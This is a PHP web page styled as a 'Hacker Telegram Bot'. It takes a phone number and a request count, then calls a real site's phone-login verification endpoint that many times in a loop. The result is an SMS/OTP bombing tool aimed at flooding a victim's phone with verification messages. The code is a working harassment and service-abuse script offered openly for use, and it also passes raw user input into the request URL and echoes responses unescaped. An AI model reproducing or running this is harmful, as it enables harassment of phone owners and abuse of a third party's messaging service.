<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Hacker Telegram Bot</title>
    <style>
        body {
            background-color: #222;
            color: #33ff33;
            font-family: 'Courier New', Courier, monospace;
            margin: 0;
            padding: 0;
            overflow: hidden;
        }
        .container {
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            width: 400px;
            padding: 20px;
            border: 2px solid #33ff33;
            border-radius: 10px;
            box-shadow: 0 0 20px rgba(51, 255, 51, 0.5);
            animation: glow 2s ease-in-out infinite alternate;
        }
        @keyframes glow {
            0% { box-shadow: 0 0 20px rgba(51, 255, 51, 0.5); }
            100% { box-shadow: 0 0 50px rgba(51, 255, 51, 1); }
        }
        label {
            display: block;
            margin-bottom: 10px;
        }
        input[type="text"], input[type="number"] {
            width: 100%;
            padding: 10px;
            margin-bottom: 20px;
            border: none;
            border-radius: 5px;
            background-color: #333;
            color: #33ff33;
        }
        button {
            padding: 10px 20px;
            border: none;
            border-radius: 5px;
            background-color: #33ff33;
            color: #222;
            font-size: 16px;
            cursor: pointer;
            transition: background-color 0.3s ease;
        }
        button:hover {
            background-color: #55ff55;
        }
        .response {
            margin-top: 20px;
            padding: 10px;
            border: 1px solid #33ff33;
            border-radius: 5px;
            background-color: #333;
            color: #33ff33;
            white-space: pre-wrap;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1 style="text-align: center;">Hacker Telegram Bot</h1>
        <form method="get">
            <label for="phone">Phone Number:</label>
            <input type="text" id="phone" name="phone" required><br><br>
            <label for="request_count">Number of Requests:</label>
            <input type="number" id="request_count" name="request_count" min="1" required><br><br>
            <button type="submit">Send Request</button>
        </form>
        <?php
        $api_url = "https://bikroy.com/data/phone_number_login/verifications/phone_login";

        if ($_SERVER['REQUEST_METHOD'] == 'GET') {
            $phone = $_GET['phone'];
            $request_count = $_GET['request_count'];

            for ($i = 0; $i < $request_count; $i++) {
                $response = file_get_contents($api_url . "?phone=" . $phone);
                echo "<div class='response'>$response</div>";
            }
        }
        ?>
    </div>
</body>
</html>
